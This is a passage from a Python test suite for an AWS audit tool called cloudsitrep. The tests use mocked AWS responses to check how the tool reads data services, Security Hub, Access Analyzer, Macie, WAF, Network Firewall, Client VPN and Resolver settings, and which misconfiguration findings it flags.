             "ClientBrokerEncryption": "TLS", "InClusterEncryption": True},
            {"ClusterName": "srv", "Type": "SERVERLESS", "KafkaVersion": "serverless", "VersionStatus": "",
             "ClientBrokerEncryption": "TLS", "InClusterEncryption": True}],
        "emr_clusters": [
            {"ClusterId": "j-long", "Name": "long", "State": "WAITING", "ReleaseLabel": "emr-7.5.0", "DaysRunning": EMR_IDLE_DAYS + 3,
             "AutoTerminate": False, "IdleTimeoutSeconds": "none", "Instances": 3},
            {"ClusterId": "j-old", "Name": "oldrel", "State": "RUNNING", "ReleaseLabel": "emr-5.20.0", "DaysRunning": 40,
             "AutoTerminate": False, "IdleTimeoutSeconds": "n/a (release)", "Instances": 2},
            {"ClusterId": "j-pol", "Name": "policy", "State": "WAITING", "ReleaseLabel": "emr-7.5.0", "DaysRunning": 40,
             "AutoTerminate": False, "IdleTimeoutSeconds": 3600},
            {"ClusterId": "j-short", "Name": "short", "State": "WAITING", "ReleaseLabel": "emr-7.5.0", "DaysRunning": 2,
             "AutoTerminate": False, "IdleTimeoutSeconds": "none"},
            {"ClusterId": "j-step", "Name": "steps", "State": "RUNNING", "ReleaseLabel": "emr-7.5.0", "DaysRunning": 20,
             "AutoTerminate": True, "IdleTimeoutSeconds": "none"},
            {"ClusterId": "j-unread", "Name": "unread", "State": "WAITING", "ReleaseLabel": "emr-7.5.0", "DaysRunning": 20,
             "AutoTerminate": False, "IdleTimeoutSeconds": "<not readable>"}],
        "sagemaker_notebooks": [
            {"NotebookName": "al1", "State": "InService", "PlatformIdentifier": "notebook-al1-v1", "DirectInternetAccess": "Enabled",
             "DaysSinceModified": NOTEBOOK_IDLE_DAYS + 5},
            {"NotebookName": "al2", "State": "Stopped", "PlatformIdentifier": "notebook-al2-v3", "DirectInternetAccess": "Disabled",
             "DaysSinceModified": 400},
            {"NotebookName": "al2023", "State": "InService", "PlatformIdentifier": "notebook-al2023-v1",
             "DirectInternetAccess": "Disabled", "DaysSinceModified": 3},
            {"NotebookName": "unread", "State": "InService", "PlatformIdentifier": "<not readable>", "DirectInternetAccess": "",
             "DaysSinceModified": 1}],
        "redshift_clusters": [
            {"ClusterIdentifier": "bad", "NodeType": "dc1.large", "Encrypted": False, "PubliclyAccessible": True,
             "SnapshotRetentionDays": 0},
            {"ClusterIdentifier": "good", "NodeType": "ra3.xlplus", "Encrypted": True, "PubliclyAccessible": False,
             "SnapshotRetentionDays": 7},
            {"ClusterIdentifier": "dc2", "NodeType": "dc2.large", "Encrypted": True, "PubliclyAccessible": False,
             "SnapshotRetentionDays": 1}]})
    found, by = _findings(res)
    hits = lambda check: {f.resource: f for f in found if f.check == check}   # noqa: E731
    pub = hits("Amazon MQ broker publicly accessible")
    assert set(pub) == {"bad"} and pub["bad"].severity == "High" and pub["bad"].action
    auto = hits("Amazon MQ broker auto minor version upgrade off")
    assert set(auto) == {"bad"} and auto["bad"].severity == "Low"
    mqv = hits("Amazon MQ engine version past end of support")
    assert set(mqv) == {"bad"} and mqv["bad"].severity == "High"
    tls = hits("MSK cluster without encryption in transit")
    assert set(tls) == {"plain", "mixed"} and all(f.severity == "Medium" for f in tls.values())
    assert by["MSK cluster without encryption in transit"].checked == 3          # serverless is not counted
    assert set(hits("MSK Kafka version deprecated")) == {"plain"}
    emr = hits(f"EMR cluster running {EMR_IDLE_DAYS}+ days without auto-termination")
    assert set(emr) == {"j-long", "j-old"} and all(f.severity == "Low" for f in emr.values())
    assert "no auto-termination policy" in emr["j-long"].detail and "has no auto-termination" in emr["j-old"].detail
    assert set(hits("EMR release past or near end of support")) == {"j-old"}
    net = hits("SageMaker notebook has direct internet access")
    assert set(net) == {"al1"} and net["al1"].severity == "Medium"
    idle = hits(f"SageMaker notebook InService for {NOTEBOOK_IDLE_DAYS}+ days")
    assert set(idle) == {"al1"} and idle["al1"].severity == "Low"
    assert set(hits("SageMaker notebook platform past end of support")) == {"al1", "al2"}
    assert set(hits("Redshift cluster not encrypted")) == {"bad"} and hits("Redshift cluster not encrypted")["bad"].severity == "High"
    assert set(hits("Redshift cluster publicly accessible")) == {"bad"}
    assert set(hits("Redshift automated snapshots off")) == {"bad"}
    dc1 = hits("Redshift cluster on DC1 node type (previous generation)")
    assert set(dc1) == {"bad"} and dc1["bad"].severity == "Medium"
    assert by["Redshift cluster not encrypted"].checked == 3


def test_data_services_in_end_of_support_and_run_state():
    from cloudsitrep import export as ex
    from cloudsitrep.lifecycle import DEPRECATED, PAST, SUPPORTED, emr_support, support_rows
    from datetime import date
    res = _synthetic({
        "mq_brokers": [{"BrokerName": "b-old", "Engine": "ACTIVEMQ", "EngineVersion": "5.15.16", "EngineSupported": False,
                        "PendingEngineVersion": "5.18"},
                       {"BrokerName": "b-ok", "Engine": "ACTIVEMQ", "EngineVersion": "5.18.4", "EngineSupported": True},
                       {"BrokerName": "b-unk", "Engine": "ACTIVEMQ", "EngineVersion": "5.18.4", "EngineSupported": ""}],
        "msk_clusters": [{"ClusterName": "k-dep", "KafkaVersion": "2.8.1", "VersionStatus": "DEPRECATED"},
                         {"ClusterName": "k-ok", "KafkaVersion": "3.9.x", "VersionStatus": "ACTIVE"},
                         {"ClusterName": "k-srv", "KafkaVersion": "serverless", "VersionStatus": ""}],
        "sagemaker_notebooks": [{"NotebookName": "n1", "PlatformIdentifier": "notebook-al1-v1"},
                                {"NotebookName": "n2", "PlatformIdentifier": "notebook-al2-v3"},
                                {"NotebookName": "n3", "PlatformIdentifier": "notebook-al2023-v1"},
                                {"NotebookName": "n4", "PlatformIdentifier": "<not readable>"}],
        "emr_clusters": [{"ClusterId": "j-1", "Name": "e1", "ReleaseLabel": "emr-5.20.0"},
                         {"ClusterId": "j-2", "Name": "e2", "ReleaseLabel": "emr-6.10.0"},
                         {"ClusterId": "j-3", "Name": "e3", "ReleaseLabel": "emr-7.5.0"}]})
    sup = {(r["ResourceType"], r["Resource"]): r for r in support_rows(res)}
    assert {k: v["Status"] for k, v in sup.items()} == {
        ("MQ Broker", "b-old"): PAST, ("MQ Broker", "b-ok"): SUPPORTED, ("MSK Cluster", "k-dep"): DEPRECATED,
        ("MSK Cluster", "k-ok"): SUPPORTED, ("SageMaker Notebook", "n1"): PAST, ("SageMaker Notebook", "n2"): PAST,
        ("SageMaker Notebook", "n3"): SUPPORTED, ("EMR Cluster", "j-1"): PAST, ("EMR Cluster", "j-2"): DEPRECATED}
    assert "pending upgrade to 5.18" in sup[("MQ Broker", "b-old")]["Note"]
    assert str(sup[("SageMaker Notebook", "n1")]["StandardSupportEnds"]) == "2024-03-31"
    assert emr_support("emr-6.5.1", date(2026, 12, 16))[0] == PAST and emr_support("emr-7.12.0", date(2026, 12, 16)) is None
    assert emr_support("emr-5.36.2", date(2026, 12, 16))[2] == "2027-06-30" and emr_support("garbage", date(2026, 12, 16)) is None
    # run state: EMR WAITING is idle but running, SageMaker InService / Stopped, Redshift available / paused
    cases = {"emr_clusters": ([{"State": "RUNNING"}, {"State": "WAITING"}, {"State": "BOOTSTRAPPING"}], {"running": 3}),
             "sagemaker_notebooks": ([{"State": "InService"}, {"State": "Stopped"}, {"State": "Pending"}], {"running": 2, "stopped": 1}),
             "redshift_clusters": ([{"State": "available"}, {"State": "paused"}, {"State": "modifying"}], {"running": 1, "stopped": 1})}
    for view, (rows, want) in cases.items():
        assert {k: v[0] for k, v in ex.run_state_split(view, rows)[1].items()} == want, view
    assert all(k in ex.all_view_keys() for k in ("mq_brokers", "msk_clusters", "emr_clusters", "sagemaker_notebooks"))


@mock_aws
def test_data_services_not_offered_in_a_region_are_skipped_without_errors(monkeypatch):
    from cloudsitrep.session import AwsContext as Ctx
    keys = ["mq_brokers", "msk_clusters", "emr_clusters", "sagemaker_notebooks", "redshift_clusters"]
    real = Ctx.service_regions
    monkeypatch.setattr(Ctx, "service_regions", lambda self, svc: {"us-gov-west-1"} if svc in (
        "mq", "kafka", "emr", "sagemaker", "redshift") else real(self, svc))
    monkeypatch.setitem(AWS_FAKES, "ListBrokers", lambda p: pytest.fail("called in a region without the service"))
    res = run_scan(AwsContext(), select(keys), [REGION], quiet=True)
    assert all(res.rows[k] == [] for k in keys) and not res.errors


def test_data_service_collectors_registered_with_policy_actions_and_sheet_notes():
    from cloudsitrep.sections import SHEET_NOTES, section_of
    load_all()
    want = {"mq_brokers": "Databases & messaging", "msk_clusters": "Databases & messaging",
            "redshift_clusters": "Databases & messaging", "emr_clusters": "Compute", "sagemaker_notebooks": "Compute"}
    policy = json.dumps(iam_policy(["all"]))
    for key, section in want.items():
        c = COLLECTORS[key]
        assert (c.group, section_of(key)) == ("ops", section) and key in SHEET_NOTES, key
        assert c.actions and all(a in policy for a in c.actions), key
    for a in ("mq:DescribeBrokerEngineTypes", "kafka:ListKafkaVersions", "elasticmapreduce:GetAutoTerminationPolicy",
              "sagemaker:DescribeNotebookInstance", "redshift:DescribeClusters"):
        assert a in policy


# ---- Security Hub, IAM Access Analyzer, Macie, WAF, Network Firewall -----------------------------

def _clienterr(code, msg, op="Op"):
    from botocore.exceptions import ClientError
    return ClientError({"Error": {"Code": code, "Message": msg}}, op)


@mock_aws
def test_securityhub_collector_not_enabled_is_a_row_and_enabled_counts_findings(monkeypatch):
    res = run_scan(AwsContext(), select(["securityhub"]), [REGION], quiet=True)
    assert not res.errors, res.errors
    assert [(r["Enabled"], r["CriticalFindings"]) for r in res.rows["securityhub"]] == [(False, "")]
    boto3.client("securityhub", region_name=REGION).enable_security_hub(EnableDefaultStandards=False)
    asked = []

    def findings(params):
        asked.append(params)
        sev = params["Filters"]["SeverityLabel"][0]["Value"]
        n = {"CRITICAL": 2, "HIGH": 100}[sev]
        return {"Findings": [{}] * n, **({"NextToken": "more"} if sev == "HIGH" else {})}    # HIGH never ends: capped
    monkeypatch.setitem(AWS_FAKES, "GetFindings", findings)
    monkeypatch.setitem(AWS_FAKES, "GetEnabledStandards", {"StandardsSubscriptions": [
        {"StandardsArn": "arn:aws:securityhub:us-east-1::standards/aws-foundational-security-best-practices/v/1.0.0",
         "StandardsStatus": "READY"},
        {"StandardsArn": "arn:aws:securityhub:::ruleset/cis-aws-foundations-benchmark/v/1.2.0", "StandardsStatus": "DELETING"}]})
    res = run_scan(AwsContext(), select(["securityhub"]), [REGION], quiet=True)
    assert not res.errors, res.errors
    (h,) = res.rows["securityhub"]
    assert h["Enabled"] is True and h["ControlFindingGenerator"] == "SECURITY_CONTROL"
    assert h["Standards"] == ("aws-foundational-security-best-practices v1.0.0 (READY), "
                              "cis-aws-foundations-benchmark v1.2.0 (DELETING)") and h["StandardsActive"] == 1
    assert (h["CriticalFindings"], h["HighFindings"], h["FindingsCapped"]) == (2, 300, True)     # 3 pages of 100, then stop
    assert len([p for p in asked if p["Filters"]["SeverityLabel"][0]["Value"] == "HIGH"]) == 3
    f = asked[0]["Filters"]
    assert f["RecordState"][0]["Value"] == "ACTIVE" and [x["Value"] for x in f["WorkflowStatus"]] == ["NEW", "NOTIFIED"]
    assert f["AwsAccountId"][0]["Value"] == "123456789012" and f["Region"][0]["Value"] == REGION


def test_securityhub_other_errors_are_not_called_not_enabled(monkeypatch):
    @mock_aws
    def go():
        monkeypatch.setitem(AWS_FAKES, "DescribeHub", lambda p: (_ for _ in ()).throw(
            _clienterr("InvalidAccessException", "The account does not have permission to perform this action")))
        res = run_scan(AwsContext(), select(["securityhub"]), [REGION], quiet=True)
        assert res.rows["securityhub"] == [] and [e["Severity"] for e in res.errors] == ["error"]
    go()


@mock_aws
def test_access_analyzer_rows_none_row_and_active_finding_counts(monkeypatch):
    res = run_scan(AwsContext(), select(["access_analyzer"]), [REGION], quiet=True)
    assert [(r["AnalyzerName"], r["Status"]) for r in res.rows["access_analyzer"]] == [("(none)", "No analyzer")]
    arn = "arn:aws:access-analyzer:us-east-1:123456789012:analyzer/ext"
    monkeypatch.setitem(AWS_FAKES, "ListAnalyzers", {"analyzers": [
        {"arn": arn, "name": "ext", "type": "ACCOUNT", "status": "ACTIVE", "createdAt": _ago(5)},
        {"arn": arn + "2", "name": "unused", "type": "ACCOUNT_UNUSED_ACCESS", "status": "ACTIVE", "createdAt": _ago(5)}]})
    seen = []

    def findings(p):
        seen.append(p)
        types = ["AWS::S3::Bucket", "AWS::S3::Bucket", "AWS::IAM::Role"]
        return {"findings": [{"resourceType": t, "status": "ACTIVE"} for t in types]}
    monkeypatch.setitem(AWS_FAKES, "ListFindingsV2", findings)
    res = run_scan(AwsContext(), select(["access_analyzer"]), [REGION], quiet=True)
    assert not res.errors, res.errors
    r = {x["AnalyzerName"]: x for x in res.rows["access_analyzer"]}
    assert set(r) == {"ext", "unused"}                      # an external-access analyzer exists: no "none" row
    assert r["ext"]["ActiveFindings"] == 3 and r["ext"]["ExternalAccess"] is True
    assert r["ext"]["ActiveByResourceType"] == "IAM::Role: 1, S3::Bucket: 2" and r["unused"]["ExternalAccess"] is False
    assert seen[0]["filter"] == {"status": {"eq": ["ACTIVE"]}}
    # only an unused-access analyzer: the region still has no external-access one
    monkeypatch.setitem(AWS_FAKES, "ListAnalyzers", {"analyzers": [r_ for r_ in AWS_FAKES["ListAnalyzers"]["analyzers"][1:]]})
    res = run_scan(AwsContext(), select(["access_analyzer"]), [REGION], quiet=True)
    assert sorted(x["AnalyzerName"] for x in res.rows["access_analyzer"]) == ["(none)", "unused"]


@mock_aws
def test_macie_not_enabled_enabled_and_paused(monkeypatch):
    monkeypatch.setitem(AWS_FAKES, "GetMacieSession", lambda p: (_ for _ in ()).throw(
        _clienterr("AccessDeniedException", "Macie is not enabled.", "GetMacieSession")))
    res = run_scan(AwsContext(), select(["macie"]), [REGION], quiet=True)
    assert not res.errors and [r["Status"] for r in res.rows["macie"]] == ["Not enabled"]
    monkeypatch.setitem(AWS_FAKES, "GetMacieSession", {"status": "ENABLED", "findingPublishingFrequency": "SIX_HOURS",
                                                       "createdAt": _ago(40)})
    monkeypatch.setitem(AWS_FAKES, "GetFindingStatistics", {"countsByGroup": [
        {"groupKey": "High", "count": 4}, {"groupKey": "Low", "count": 9}]})
    monkeypatch.setitem(AWS_FAKES, "ListClassificationJobs", {"items": [{"jobId": "a", "createdAt": _ago(9)},
                                                                       {"jobId": "b", "createdAt": _ago(2)}]})
    res = run_scan(AwsContext(), select(["macie"]), [REGION], quiet=True)
    (m,) = res.rows["macie"]
    assert not res.errors and (m["Status"], m["HighFindings"], m["MediumFindings"], m["LowFindings"], m["ClassificationJobs"]) == (
        "ENABLED", 4, 0, 9, 2)
    assert m["FindingPublishingFrequency"] == "SIX_HOURS" and m["LastJobCreated"] is not None
    monkeypatch.setitem(AWS_FAKES, "GetMacieSession", {"status": "PAUSED"})
    monkeypatch.setitem(AWS_FAKES, "GetFindingStatistics", lambda p: pytest.fail("statistics read while paused"))
    res = run_scan(AwsContext(), select(["macie"]), [REGION], quiet=True)
    assert [(r["Status"], r["HighFindings"]) for r in res.rows["macie"]] == [("PAUSED", "")]


@mock_aws
def test_macie_is_skipped_where_the_sdk_has_no_endpoint(monkeypatch):
    from cloudsitrep.session import AwsContext as Ctx
    real = Ctx.service_regions
    monkeypatch.setattr(Ctx, "service_regions", lambda self, svc: {"us-west-2"} if svc == "macie2" else real(self, svc))
    monkeypatch.setitem(AWS_FAKES, "GetMacieSession", lambda p: pytest.fail("called in a region without Macie"))
    res = run_scan(AwsContext(), select(["macie"]), [REGION], quiet=True)
    assert res.rows["macie"] == [] and not res.errors


@mock_aws
def test_waf_collector_lists_regional_acls_and_what_they_protect(monkeypatch):
    waf = boto3.client("wafv2", region_name=REGION)
    vis = {"SampledRequestsEnabled": True, "CloudWatchMetricsEnabled": True, "MetricName": "m"}
    rule = {"Name": "r", "Priority": 0, "OverrideAction": {"None": {}}, "VisibilityConfig": vis, "Statement": {
        "ManagedRuleGroupStatement": {"VendorName": "AWS", "Name": "AWSManagedRulesCommonRuleSet"}}}
    summary = waf.create_web_acl(Name="edge", Scope="REGIONAL", DefaultAction={"Block": {}}, VisibilityConfig=vis,
                                 Rules=[rule])["Summary"]
    waf.create_web_acl(Name="idle", Scope="REGIONAL", DefaultAction={"Allow": {}}, VisibilityConfig=vis)
    alb = "arn:aws:elasticloadbalancing:us-east-1:123456789012:loadbalancer/app/web/1"

    def protects(p):
        if p["WebACLArn"] != summary["ARN"]:
            return {"ResourceArns": []}
        return {"ResourceArns": [alb] if p["ResourceType"] == "APPLICATION_LOAD_BALANCER" else []}
    monkeypatch.setitem(AWS_FAKES, "ListResourcesForWebACL", protects)
    cf = []
    monkeypatch.setitem(AWS_FAKES, "ListDistributionsByWebACLId", lambda p: cf.append(p) or {"DistributionList": {
        "Items": [{"Id": "E1"}], "Quantity": 1}})
    res = run_scan(AwsContext(), select(["waf_web_acls"]), [REGION], quiet=True)
    assert not res.errors, res.errors
    reg = {x["Name"]: x for x in res.rows["waf_web_acls"] if x["Scope"] == "REGIONAL"}
    assert reg["edge"]["DefaultAction"] == "Block" and reg["edge"]["Rules"] == 1
    assert reg["edge"]["ManagedRuleGroups"] == "AWSManagedRulesCommonRuleSet" and reg["edge"]["ProtectedResources"] == "1 ALB"
    assert reg["edge"]["_resources"] == [alb] and reg["edge"]["_resources_read"] is True
    assert reg["idle"]["ProtectedResources"] == "(nothing associated)" and reg["idle"]["DefaultAction"] == "Allow"


@mock_aws
def test_waf_unreadable_association_marks_the_region_partial_and_unavailable_types_are_skipped(monkeypatch):
    waf = boto3.client("wafv2", region_name=REGION)
    waf.create_web_acl(Name="a", Scope="REGIONAL", DefaultAction={"Allow": {}}, VisibilityConfig={
        "SampledRequestsEnabled": True, "CloudWatchMetricsEnabled": True, "MetricName": "m"})

    def lister(p):
        if p["ResourceType"] == "APPSYNC":
            raise _clienterr("WAFInvalidParameterException", "not available here")     # skipped silently
        if p["ResourceType"] == "API_GATEWAY":
            raise _clienterr("AccessDeniedException", "no")
        return {"ResourceArns": []}
    monkeypatch.setitem(AWS_FAKES, "ListResourcesForWebACL", lister)
    monkeypatch.setitem(AWS_FAKES, "ListDistributionsByWebACLId", {"DistributionList": {"Items": [], "Quantity": 0}})
    res = run_scan(AwsContext(), select(["waf_web_acls"]), [REGION], quiet=True)
    reg = [x for x in res.rows["waf_web_acls"] if x["Scope"] == "REGIONAL"][0]
    assert reg["ProtectedResources"] == "<not readable>" and reg["_resources_read"] is False
    assert [(e["Code"], e["Severity"]) for e in res.errors] == [("AccessDeniedException", "partial")]


@mock_aws
def test_network_firewall_collector_rows(monkeypatch):
    arn = "arn:aws:network-firewall:us-east-1:123456789012:firewall/edge"
    monkeypatch.setitem(AWS_FAKES, "ListFirewalls", {"Firewalls": [{"FirewallName": "edge", "FirewallArn": arn}]})
    monkeypatch.setitem(AWS_FAKES, "DescribeFirewall", {"Firewall": {
        "FirewallName": "edge", "FirewallArn": arn, "VpcId": "vpc-1", "DeleteProtection": False,
        "FirewallPolicyChangeProtection": True, "SubnetChangeProtection": False,
        "FirewallPolicyArn": "arn:aws:network-firewall:us-east-1:123456789012:firewall-policy/strict",
        "SubnetMappings": [{"SubnetId": "subnet-1"}, {"SubnetId": "subnet-2"}], "FirewallId": "x"},
        "FirewallStatus": {"Status": "READY", "ConfigurationSyncStateSummary": "IN_SYNC", "SyncStates": {
            "us-east-1a": {"Attachment": {"SubnetId": "subnet-1", "Status": "READY"}},
            "us-east-1b": {"Attachment": {"SubnetId": "subnet-2", "Status": "CREATING"}}}}})
    res = run_scan(AwsContext(), select(["network_firewalls"]), [REGION], quiet=True)
    assert not res.errors, res.errors
    (f,) = res.rows["network_firewalls"]
    assert (f["FirewallName"], f["Status"], f["ConfigSync"], f["Policy"], f["DeleteProtection"]) == (
        "edge", "READY", "IN_SYNC", "strict", False)
    assert f["Endpoints"] == "us-east-1a: READY, us-east-1b: CREATING" and f["Subnets"] == "subnet-1, subnet-2"
    assert f["_vpc"] == "vpc-1" and f["_subnets"] == ["subnet-1", "subnet-2"]
    monkeypatch.setitem(AWS_FAKES, "DescribeFirewall", lambda p: (_ for _ in ()).throw(_clienterr("AccessDeniedException", "no")))
    res = run_scan(AwsContext(), select(["network_firewalls"]), [REGION], quiet=True)
    assert [x["Status"] for x in res.rows["network_firewalls"]] == ["<not readable>"]
    assert any(e["Severity"] == "partial" for e in res.errors)


def test_security_collectors_registered_with_policy_actions_and_sheet_notes():
    from cloudsitrep.sections import SHEET_NOTES, section_of
    load_all()
    want = {"securityhub": "Security & compliance", "access_analyzer": "Security & compliance",
            "macie": "Security & compliance",
            "waf_web_acls": "Network", "network_firewalls": "Network"}
    policy = json.dumps(iam_policy(["all"]))
    for key, section in want.items():
        c = COLLECTORS[key]
        assert (c.group, section_of(key)) == ("ops", section) and key in SHEET_NOTES, key
        assert c.actions and all(a in policy for a in c.actions), key
    for a in ("securityhub:GetFindings", "access-analyzer:ListFindings", "macie2:GetFindingStatistics",
              "wafv2:ListResourcesForWebACL", "network-firewall:DescribeFirewall", "cloudfront:ListDistributionsByWebACLId"):
        assert a in policy
    assert all(a.split(":")[1].startswith(("Describe", "List", "Get")) for k in want for a in COLLECTORS[k].actions)


def test_security_service_ops_checks_positive_and_negative():
    alb = "arn:aws:elasticloadbalancing:us-east-1:123456789012:loadbalancer/app/%s/1"
    res = _synthetic({
        "securityhub": [
            {"Region": "us-east-1", "Enabled": True, "StandardsActive": 1, "CriticalFindings": 2, "HighFindings": 300,
             "FindingsCapped": True},
            {"Region": "us-east-2", "Enabled": False, "StandardsActive": "", "CriticalFindings": "", "HighFindings": ""},
            {"Region": "us-west-1", "Enabled": True, "StandardsActive": 0, "CriticalFindings": 0, "HighFindings": 0},
            {"Region": "us-west-2", "Enabled": True, "StandardsActive": "", "CriticalFindings": "", "HighFindings": ""}],
        "access_analyzer": [
            {"Region": "us-east-1", "AnalyzerName": "ext", "Status": "ACTIVE", "ExternalAccess": True, "ActiveFindings": 3,
             "ActiveByResourceType": "S3::Bucket: 3"},
            {"Region": "us-east-1", "AnalyzerName": "unused", "Status": "ACTIVE", "ExternalAccess": False, "ActiveFindings": 40},
            {"Region": "us-east-2", "AnalyzerName": "(none)", "Status": "No analyzer", "ExternalAccess": False},
            {"Region": "us-west-1", "AnalyzerName": "clean", "Status": "ACTIVE", "ExternalAccess": True, "ActiveFindings": 0},
            {"Region": "us-west-2", "AnalyzerName": "unread", "Status": "ACTIVE", "ExternalAccess": True, "ActiveFindings": ""}],
        "macie": [
            {"Region": "us-east-1", "Status": "ENABLED", "HighFindings": 4},
            {"Region": "us-east-2", "Status": "Not enabled", "HighFindings": ""},
            {"Region": "us-west-1", "Status": "Not enabled", "HighFindings": ""},      # no buckets here: not flagged
            {"Region": "us-west-2", "Status": "PAUSED", "HighFindings": ""}],
        "s3_buckets": [{"Bucket": "a", "BucketRegion": "us-east-2"}, {"Bucket": "b", "BucketRegion": "us-west-2"}],
        "load_balancers": [
            {"Name": "bare", "Type": "application", "Scheme": "internet-facing", "_arn": alb % "bare"},
            {"Name": "covered", "Type": "application", "Scheme": "internet-facing", "_arn": alb % "covered"},
            {"Name": "internal", "Type": "application", "Scheme": "internal", "_arn": alb % "internal"},
            {"Name": "nlb", "Type": "network", "Scheme": "internet-facing", "_arn": alb % "nlb"},
            {"Name": "elsewhere", "Type": "application", "Scheme": "internet-facing", "_arn": alb % "elsewhere",
             "Region": "us-east-2"}],
        "api_gateways": [
            {"Name": "open", "ApiId": "a1", "Type": "REST", "Endpoint": "REGIONAL"},
            {"Name": "guarded", "ApiId": "a2", "Type": "REST", "Endpoint": "EDGE"},
            {"Name": "private", "ApiId": "a3", "Type": "REST", "Endpoint": "PRIVATE"},
            {"Name": "http", "ApiId": "a4", "Type": "HTTP", "Endpoint": "https://a4.execute-api.us-east-1.amazonaws.com"}],
        "waf_web_acls": [
            {"Name": "acl", "Scope": "REGIONAL", "_resources_read": True, "_resources": [
                alb % "covered", "arn:aws:apigateway:us-east-1::/restapis/a2/stages/prod"]},
            {"Name": "cf", "Scope": "CLOUDFRONT", "_resources_read": True, "_resources": ["E1"]},
            {"Name": "unread", "Scope": "REGIONAL", "Region": "us-east-2", "_resources_read": False, "_resources": []}],
        "network_firewalls": [{"FirewallName": "open", "DeleteProtection": False, "VpcId": "vpc-1"},
                              {"FirewallName": "safe", "DeleteProtection": True},
                              {"FirewallName": "unread", "DeleteProtection": None}]})
    found, by = _findings(res)
    hits = lambda check: {f.resource: f for f in found if f.check == check}   # noqa: E731

    off = hits("Security Hub not enabled in region")
    assert set(off) == {"us-east-2"} and off["us-east-2"].severity == "Medium" and by["Security Hub not enabled in region"].checked == 4
    assert set(hits("Security Hub enabled with no standards")) == {"us-west-1"}
    assert hits("Security Hub enabled with no standards")["us-west-1"].severity == "Low"
    sh = hits("Security Hub critical or high findings open")
    assert set(sh) == {"us-east-1"} and sh["us-east-1"].severity == "High" and "2+ critical and 300+ high" in sh["us-east-1"].detail
    assert by["Security Hub critical or high findings open"].checked == 2          # off and unread regions are not counted

    none = hits("No IAM Access Analyzer in region")
    assert set(none) == {"us-east-2"} and none["us-east-2"].severity == "Low"
    ext = hits("IAM Access Analyzer has active external-access findings")
    assert set(ext) == {"ext"} and ext["ext"].severity == "High" and "3 active external-access" in ext["ext"].detail
    assert "S3::Bucket: 3" in ext["ext"].detail

    mac = hits("Macie not enabled where S3 buckets exist")
    assert set(mac) == {"us-east-2", "us-west-2"} and mac["us-east-2"].severity == "Low"
    assert "PAUSED" in mac["us-west-2"].detail
    mh = hits("Macie high-severity findings open")
    assert set(mh) == {"us-east-1"} and mh["us-east-1"].severity == "High"

    waf = hits("Public-facing load balancer or API without a WAF web ACL")
    assert set(waf) == {"bare", "a1"} and all(f.severity == "Medium" for f in waf.values())   # a2 covered, a3 private, a4 HTTP API, us-east-2 unread
    assert by["Public-facing load balancer or API without a WAF web ACL"].checked == 4
    nf = hits("Network Firewall without delete protection")
    assert set(nf) == {"open"} and nf["open"].severity == "Low" and "update-firewall-delete-protection --firewall-name open" in nf["open"].fix
    assert by["Network Firewall without delete protection"].checked == 2
    assert all(f.action for f in found if f.check in by and f.check.startswith(("Security Hub", "Macie", "No IAM", "IAM Access", "Public-facing")))


# ---- Client VPN, Route 53 Resolver, Transfer Family, Global Accelerator -----------------------------

def _fake_all(monkeypatch, **ops):
    for op, resp in ops.items():
        monkeypatch.setitem(AWS_FAKES, op, resp)


@mock_aws
def test_client_vpn_collector_rows(monkeypatch):
    ep = {"ClientVpnEndpointId": "cvpn-endpoint-0a1", "Description": "staff", "Status": {"Code": "available"},
          "ClientCidrBlock": "10.99.0.0/22", "VpcId": "vpc-1", "SecurityGroupIds": ["sg-1"], "SplitTunnel": True,
          "TransportProtocol": "udp", "VpnPort": 443, "ServerCertificateArn": "arn:aws:acm:us-east-1:123456789012:certificate/x",
          "AuthenticationOptions": [{"Type": "certificate-authentication"}, {"Type": "federated-authentication"}],
          "ConnectionLogOptions": {"Enabled": False}, "DnsServers": ["10.0.0.2"], "SessionTimeoutHours": 12,
          "SelfServicePortalUrl": "https://self-service.clientvpn.amazonaws.com/endpoints/cvpn-endpoint-0a1",
          "Tags": [{"Key": "Name", "Value": "staff-vpn"}]}
    gone = dict(ep, ClientVpnEndpointId="cvpn-endpoint-gone", Status={"Code": "deleted"})
    _fake_all(monkeypatch, DescribeClientVpnEndpoints={"ClientVpnEndpoints": [gone, ep]},
              DescribeClientVpnTargetNetworks={"ClientVpnTargetNetworks": [
                  {"TargetNetworkId": "subnet-a", "Status": {"Code": "associated"}},
                  {"TargetNetworkId": "subnet-old", "Status": {"Code": "disassociated"}}]})
    res = run_scan(AwsContext(), select(["client_vpn_endpoints"]), [REGION], quiet=True)
    assert not res.errors, res.errors
    (r,) = res.rows["client_vpn_endpoints"]
    assert (r["Name"], r["Status"], r["Transport"], r["Authentication"]) == ("staff-vpn", "available", "udp/443", "Certificate, SAML")
    assert (r["ConnectionLogging"], r["SplitTunnel"], r["SelfServicePortal"]) == (False, True, True)
    assert r["AssociatedSubnets"] == "subnet-a" and r["_subnets"] == ["subnet-a"] and r["_vpc"] == "vpc-1"
    monkeypatch.setitem(AWS_FAKES, "DescribeClientVpnTargetNetworks",
                        lambda p: (_ for _ in ()).throw(_clienterr("UnauthorizedOperation", "no")))
    res = run_scan(AwsContext(), select(["client_vpn_endpoints"]), [REGION], quiet=True)
    (r,) = res.rows["client_vpn_endpoints"]
    assert r["AssociatedSubnets"] == "<not readable>" and r["_subnets"] == [] and [e["Severity"] for e in res.errors] == ["partial"]


@mock_aws
def test_resolver_collectors_rows(monkeypatch):
    _fake_all(monkeypatch,
              ListResolverEndpoints={"ResolverEndpoints": [
                  {"Id": "rslvr-in-1", "Name": "from-onprem", "Direction": "INBOUND", "Status": "OPERATIONAL", "HostVPCId": "vpc-1",
                   "IpAddressCount": 2, "SecurityGroupIds": ["sg-1"], "Arn": "arn:aws:route53resolver:us-east-1:1:resolver-endpoint/rslvr-in-1"},
                  {"Id": "rslvr-out-1", "Direction": "OUTBOUND", "Status": "OPERATIONAL", "HostVPCId": "vpc-1", "IpAddressCount": 1}]},
              ListResolverEndpointIpAddresses=lambda p: {"IpAddresses": [
                  {"SubnetId": "subnet-a", "Ip": "10.0.1.5"}, {"SubnetId": "subnet-b", "Ip": "10.0.2.5"}][:2 if p["ResolverEndpointId"] == "rslvr-in-1" else 1]},
              ListResolverRules={"ResolverRules": [
                  {"Id": "rslvr-autodefined-rr-internet-resolver", "RuleType": "SYSTEM", "DomainName": "."},
                  {"Id": "rslvr-rr-1", "Name": "corp", "DomainName": "corp.example.com.", "RuleType": "FORWARD", "Status": "COMPLETE",
                   "ResolverEndpointId": "rslvr-out-1", "OwnerId": "123456789012", "ShareStatus": "NOT_SHARED",
                   "TargetIps": [{"Ip": "10.9.9.9", "Port": 53}]}]},
